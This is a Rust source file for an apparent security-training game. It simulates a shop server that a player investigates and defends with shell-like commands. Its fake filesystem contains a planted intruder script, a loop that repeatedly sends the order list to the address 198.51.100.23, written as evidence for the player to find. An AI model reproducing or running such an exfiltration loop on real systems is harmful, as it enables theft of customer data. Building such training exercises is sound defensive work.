//! The commands of the simulated server.

use serde::Serialize;

use crate::firewall::{Range, Rule};
use crate::{Machine, SERVICES, SSH_PORT, Status};

pub const HOME: &str = "/home/guest";
pub const ACCESS_LOG: &str = "/var/log/access.log";
const AUTH_LOG: &str = "/var/log/auth.log";
const NOTES: &str = "/home/guest/notes.txt";
const INTRUDER_FILE: &str = "/tmp/.cache/sync";
const FILES: [&str; 5] = [NOTES, ACCESS_LOG, AUTH_LOG, INTRUDER_FILE, "/etc/shop.conf"];

const MAX_LINE: usize = 200;
const DEFAULT_LINES: usize = 10;

const HELP: &str = "\
Look around
  ls, cd, cat, tail, head    files; the logs are in /var/log
  grep WORD FILE             lines that contain a word
  ps                         what is running
  ports                      which doors are open
Act
  block ADDRESS              refuse an address, or a range like 192.0.2.0/24
  limit PATH N/min           at most N requests a minute from each address
  unblock, unlimit, rules    undo a rule, or list them
  kill PID, start NAME       stop or start a program
  close PORT, open PORT      close or open a door";

const NOTES_TEXT: &str = "\
Welcome. This server runs a small shoe shop.
Something is wrong today. I don't know what, or how many things.
- Every request is in /var/log/access.log
- The programs that run are in 'ps', the open doors in 'ports'
- The whole office at 192.0.2.10 shares one address. They are customers!
Please keep the shop open while you fix it.";

const CONF_TEXT: &str = "\
port 443    the shop
port 8081   preview tool for the redesign. Remove when it is finished!";

const INTRUDER_TEXT: &str = "\
#!/bin/sh
# copies the order list somewhere else, again and again
while true; do send /data/orders 198.51.100.23; sleep 60; done";

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Reply {
    pub lines: Vec<String>,
    pub is_error: bool,
    /// The screen should be emptied first
    pub is_clear: bool,
    pub folder: String,
    pub status: Status,
}

type Output = Result<Vec<String>, String>;

impl Machine {
    pub fn run(&mut self, line: &str) -> Reply {
        let is_clear = line.trim() == "clear";
        let output = if line.chars().count() > MAX_LINE {
            Err("That line is too long for this small machine.".to_owned())
        } else if is_clear {
            Ok(Vec::new())
        } else {
            self.pipeline(line)
        };
        let is_error = output.is_err();
        Reply {
            lines: output.unwrap_or_else(|message| vec![message]),
            is_error,
            is_clear,
            folder: self.folder.replacen(HOME, "~", 1),
            status: self.status(),
        }
    }

    fn pipeline(&mut self, line: &str) -> Output {
        let stages = split(line)?;
        if stages.len() == 1 && stages[0].is_empty() {
            return Ok(Vec::new());
        }
        self.totals.commands += 1;
        let mut input = None;
        for words in &stages {
            let words: Vec<_> = words.iter().map(String::as_str).collect();
            input = Some(self.command(&words, input)?);
        }
        Ok(input.unwrap_or_default())
    }

    fn command(&mut self, words: &[&str], input: Option<Vec<String>>) -> Output {
        let Some((&name, args)) = words.split_first() else {
            return Err("There is nothing on one side of the |.".to_owned());
        };
        match (name, args) {
            ("help", _) => Ok(text(HELP)),
            ("pwd", _) => Ok(vec![self.folder.clone()]),
            ("whoami", _) => Ok(vec!["guest, and in charge for now".to_owned()]),
            ("echo", _) => Ok(vec![args.join(" ")]),
            ("ls", _) => self.list(args),
            ("cd", _) => self.change_folder(args.first().copied().unwrap_or("~")),
            ("cat", _) => self.read(args, input),
            ("head" | "tail", _) => self.part(name, args, input),
            ("grep", _) => self.search(args, input),
            ("wc", _) => {
                let files: Vec<_> = args.iter().copied().filter(|arg| *arg != "-l").collect();
                Ok(vec![self.read(&files, input)?.len().to_string()])
            }
            ("ps" | "top", _) => Ok(self.list_processes()),
            ("ports" | "netstat" | "ss", _) => Ok(self.list_ports()),
            ("rules", _) => Ok(self.list_rules()),
            ("kill", [.., target]) => self.kill(target),
            ("start", [name]) => self.start(name),
            ("close", [port]) => self.change_port(port, false),
            ("open", [port]) => self.change_port(port, true),
            ("block", [range]) => {
                let rule = Rule::Block(parse_range(range)?);
                self.add_rule(rule)
            }
            ("unblock", [range]) => {
                let range = parse_range(range)?;
                self.removed(|machine| machine.firewall.remove_block(range))
            }
            ("limit", [path, amount]) => {
                let rule = parse_limit(path, amount)?;
                self.add_rule(rule)
            }
            ("unlimit", [path]) => self.removed(|machine| machine.firewall.remove_limit(path)),
            ("sudo", [_, ..]) => self.command(args, input),
            ("rm", _) => Err("Nothing gets deleted here. You may need it as evidence.".to_owned()),
            ("exit" | "logout", _) => Err("The shop still needs you.".to_owned()),
            ("kill", _) => Err("Which one? For example: kill 340".to_owned()),
            ("start", _) => Err("Which one? For example: start shop".to_owned()),
            ("close" | "open", _) => Err(format!("Which port? For example: {name} 443")),
            ("block" | "unblock", _) => {
                Err(format!("Which address? For example: {name} 192.0.2.99"))
            }
            ("limit", _) => Err("For example: limit /cart 30/min".to_owned()),
            ("unlimit", _) => Err("For example: unlimit /cart".to_owned()),
            _ => Err(format!("{name}: this machine doesn't know that. Try help.")),
        }
    }

    /// The lines of a file, or `None` if there is no such file.
    fn open_file(&mut self, path: &str) -> Option<Vec<String>> {
        match path {
            NOTES => Some(text(NOTES_TEXT)),
            INTRUDER_FILE => Some(text(INTRUDER_TEXT)),
            "/etc/shop.conf" => Some(text(CONF_TEXT)),
            AUTH_LOG => Some(self.auth_log.iter().cloned().collect()),
            ACCESS_LOG => {
                self.seen.log = true;
                Some(self.access_log.iter().cloned().collect())
            }
            _ => None,
        }
    }

    fn resolve(&self, path: &str) -> String {
        let full = match path.strip_prefix('~') {
            Some(rest) => format!("{HOME}/{rest}"),
            None if path.starts_with('/') => path.to_owned(),
            None => format!("{}/{path}", self.folder),
        };
        let mut parts = Vec::new();
        for part in full.split('/') {
            match part {
                "" | "." => {}
                ".." => {
                    parts.pop();
                }
                _ => parts.push(part),
            }
        }
        format!("/{}", parts.join("/"))
    }

    fn list(&self, args: &[&str]) -> Output {
        let (flags, paths): (Vec<&str>, Vec<&str>) =
            args.iter().partition(|arg| arg.starts_with('-'));
        let shows_hidden = flags.iter().any(|flag| flag.contains('a'));
        let path = self.resolve(paths.first().copied().unwrap_or("."));
        if FILES.contains(&path.as_str()) {
            return Ok(vec![path]);
        }
        let Some(mut names) = children(&path) else {
            return Err(format!("{path}: there is nothing there."));
        };
        let has_hidden = names.iter().any(|name| name.starts_with('.'));
        names.retain(|name| shows_hidden || !name.starts_with('.'));
        if names.is_empty() && has_hidden {
            names.push("Nothing to see, except hidden files. Try ls -a.".to_owned());
        }
        Ok(names)
    }

    fn change_folder(&mut self, path: &str) -> Output {
        let path = self.resolve(path);
        if children(&path).is_none() {
            return Err(format!("{path}: that is not a folder."));
        }
        self.folder = path;
        Ok(Vec::new())
    }

    fn read(&mut self, paths: &[&str], input: Option<Vec<String>>) -> Output {
        if paths.is_empty() {
            return input.ok_or_else(|| "Which file? For example: cat notes.txt".to_owned());
        }
        let mut lines = Vec::new();
        for path in paths {
            let path = self.resolve(path);
            match self.open_file(&path) {
                Some(file) => lines.extend(file),
                None if children(&path).is_some() => {
                    return Err(format!("{path} is a folder. Try ls {path}"));
                }
                None => return Err(format!("{path}: there is no such file.")),
            }
        }
        Ok(lines)
    }

    /// `head` and `tail`, with `-n 5`, `-n5` or `-5`.
    fn part(&mut self, name: &str, args: &[&str], input: Option<Vec<String>>) -> Output {
        let mut count = DEFAULT_LINES;
        let mut paths = Vec::new();
        let mut args = args.iter();
        while let Some(arg) = args.next() {
            let amount = match arg.strip_prefix('-') {
                Some("n") => args.next().copied().unwrap_or_default(),
                // There is always something new here, so following is implied
                Some("f") => continue,
                Some(flag) => flag.strip_prefix('n').unwrap_or(flag),
                None => {
                    paths.push(*arg);
                    continue;
                }
            };
            count = amount
                .parse()
                .map_err(|_| format!("For example: {name} -n 20 {ACCESS_LOG}"))?;
        }
        let mut lines = self.read(&paths, input)?;
        if name == "tail" {
            lines.drain(..lines.len().saturating_sub(count));
        } else {
            lines.truncate(count);
        }
        Ok(lines)
    }

    fn search(&mut self, args: &[&str], input: Option<Vec<String>>) -> Output {
        let args: Vec<_> = args
            .iter()
            .copied()
            .filter(|arg| !matches!(*arg, "-i" | "-n" | "-r"))
            .collect();
        let Some((word, paths)) = args.split_first() else {
            return Err(format!("For example: grep login {ACCESS_LOG}"));
        };
        let word = word.to_lowercase();
        let mut lines = self.read(paths, input)?;
        lines.retain(|line| line.to_lowercase().contains(&word));
        Ok(lines)
    }

    fn list_processes(&mut self) -> Vec<String> {
        self.seen.processes = true;
        let mut lines = vec![format!("{:<6}{:<6}{:<10}DETAIL", "PID", "USER", "NAME")];
        lines.extend(self.processes.iter().map(|process| {
            let (pid, user, name) = (process.pid, process.user, process.name);
            format!("{pid:<6}{user:<6}{name:<10}{}", process.detail)
        }));
        lines
    }

    fn list_ports(&mut self) -> Vec<String> {
        self.seen.ports = true;
        let mut lines = vec![format!("{:<6}{:<8}DETAIL", "PORT", "STATE")];
        lines.extend(self.ports.iter().map(|port| {
            let state = if port.is_open { "open" } else { "closed" };
            format!("{:<6}{state:<8}{}", port.number, port.detail)
        }));
        lines
    }

    fn list_rules(&self) -> Vec<String> {
        let rules = self.firewall.rules();
        if rules.is_empty() {
            return vec!["No rules. Everything is allowed.".to_owned()];
        }
        rules.iter().map(Rule::to_string).collect()
    }

    fn kill(&mut self, target: &str) -> Output {
        let process = self
            .processes
            .iter()
            .find(|process| process.name == target || process.pid.to_string() == target);
        let Some(name) = process.map(|process| process.name) else {
            return Err(format!("{target} is not running. See ps."));
        };
        self.stop(name);
        Ok(vec![format!("Stopped {name}.")])
    }

    fn start(&mut self, name: &str) -> Output {
        if self.is_running(name) {
            return Err(format!("{name} is already running."));
        }
        let Some(service) = SERVICES.iter().find(|service| service.name == name) else {
            return Err("You can start web, shop and database.".to_owned());
        };
        self.processes.push(*service);
        self.processes.sort_by_key(|process| process.pid);
        Ok(vec![format!("Started {name}.")])
    }

    fn change_port(&mut self, text: &str, is_open: bool) -> Output {
        let port = text
            .parse::<u16>()
            .ok()
            .and_then(|number| self.ports.iter().find(|port| port.number == number));
        let Some(port) = port else {
            return Err(format!("Nothing uses port {text}. See ports."));
        };
        let number = port.number;
        let state = if is_open { "open" } else { "closed" };
        if number == SSH_PORT && !is_open {
            return Err("That is your own connection. You would lock yourself out.".to_owned());
        }
        if port.is_open == is_open {
            return Err(format!("Port {number} is already {state}."));
        }
        self.set_port(number, is_open);
        Ok(vec![format!("Port {number} is {state}.")])
    }

    fn add_rule(&mut self, rule: Rule) -> Output {
        let line = format!("Added: {rule}");
        self.firewall.add(rule)?;
        Ok(vec![line])
    }

    fn removed(&mut self, remove: impl FnOnce(&mut Self) -> bool) -> Output {
        if remove(self) {
            Ok(vec!["Rule removed.".to_owned()])
        } else {
            Err("There is no such rule. See rules.".to_owned())
        }
    }
}

fn text(content: &str) -> Vec<String> {
    content.lines().map(str::to_owned).collect()
}

/// What a folder contains, or `None` if it is not a folder.
fn children(folder: &str) -> Option<Vec<String>> {
    let prefix = format!("{}/", folder.trim_end_matches('/'));
    let mut names: Vec<_> = FILES
        .iter()
        .filter_map(|file| file.strip_prefix(&prefix))
        .map(|rest| match rest.split_once('/') {
            Some((name, _)) => format!("{name}/"),
            None => rest.to_owned(),
        })
        .collect();
    names.sort();
    names.dedup();
    (!names.is_empty()).then_some(names)
}

fn parse_range(text: &str) -> Result<Range, String> {
    Range::parse(text).ok_or_else(|| format!("{text} is not an address. They look like 192.0.2.99"))
}

fn parse_limit(path: &str, amount: &str) -> Result<Rule, String> {
    let number = amount.strip_suffix("/min").unwrap_or(amount).parse();
    match number {
        Ok(per_minute) if path.starts_with('/') => Ok(Rule::Limit {
            path: path.to_owned(),
            per_minute,
        }),
        _ => Err("A limit needs a path and a number: limit /cart 30/min".to_owned()),
    }
}

/// Words of each stage between pipes. Quotes keep words together.
fn split(line: &str) -> Result<Vec<Vec<String>>, String> {
    let mut stages = vec![Vec::new()];
    let mut word: Option<String> = None;
    let mut quote = None;
    for letter in line.chars() {
        match quote {
            Some(open) if letter == open => quote = None,
            Some(_) => word.get_or_insert_default().push(letter),
            None if letter == '\'' || letter == '"' => {
                quote = Some(letter);
                word.get_or_insert_default();
            }
            None if letter == '|' || letter.is_whitespace() => {
                if let Some(stage) = stages.last_mut() {
                    stage.extend(word.take());
                }
                if letter == '|' {
                    stages.push(Vec::new());
                }
            }
            None => word.get_or_insert_default().push(letter),
        }
    }
    if quote.is_some() {
        return Err("A quote is still open.".to_owned());
    }
    if let Some(stage) = stages.last_mut() {
        stage.extend(word);
    }
    Ok(stages)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(lines: &[&str]) -> Reply {
        let mut machine = Machine::new(7);
        let mut replies: Vec<_> = lines.iter().map(|line| machine.run(line)).collect();
        replies.pop().unwrap()
    }

    #[test]
    fn files_and_folders_can_be_found() {
        assert_eq!(run(&["ls"]).lines, ["notes.txt"]);
        assert_eq!(run(&["ls /"]).lines, ["etc/", "home/", "tmp/", "var/"]);
        assert_eq!(
            run(&["cd /var/log", "ls"]).lines,
            ["access.log", "auth.log"]
        );
        assert_eq!(run(&["cd ../../../..", "pwd"]).lines, ["/"]);
        assert_eq!(run(&["ls -a /tmp"]).lines, [".cache/"]);
        assert!(run(&["cd /nowhere"]).is_error);
        assert!(run(&["cat /var"]).is_error);
    }

    #[test]
    fn the_log_can_be_searched_and_counted() {
        let attacks = run(&["cat /var/log/access.log | grep 203.0.113.7 | tail -3"]);
        assert_eq!(attacks.lines.len(), 3);
        assert!(attacks.lines.iter().all(|line| line.contains("/login 401")));
        let count = run(&["grep '/login 401' /var/log/access.log | wc -l"]);
        assert_eq!(count.lines, ["28"]);
    }

    #[test]
    fn mistakes_get_an_explanation() {
        for line in [
            "block me",
            "limit login 5",
            "limit /login many",
            "kill 9",
            "close 22",
            "| |",
            "cat",
            "tail -n x",
            "grep",
            "cat 'notes.txt",
            "vim",
        ] {
            let reply = run(&[line]);
            assert!(reply.is_error && !reply.lines[0].is_empty(), "{line}");
        }
        assert!(run(&[&"a".repeat(MAX_LINE + 1)]).is_error);
        assert!(run(&["   "]).lines.is_empty());
    }
}
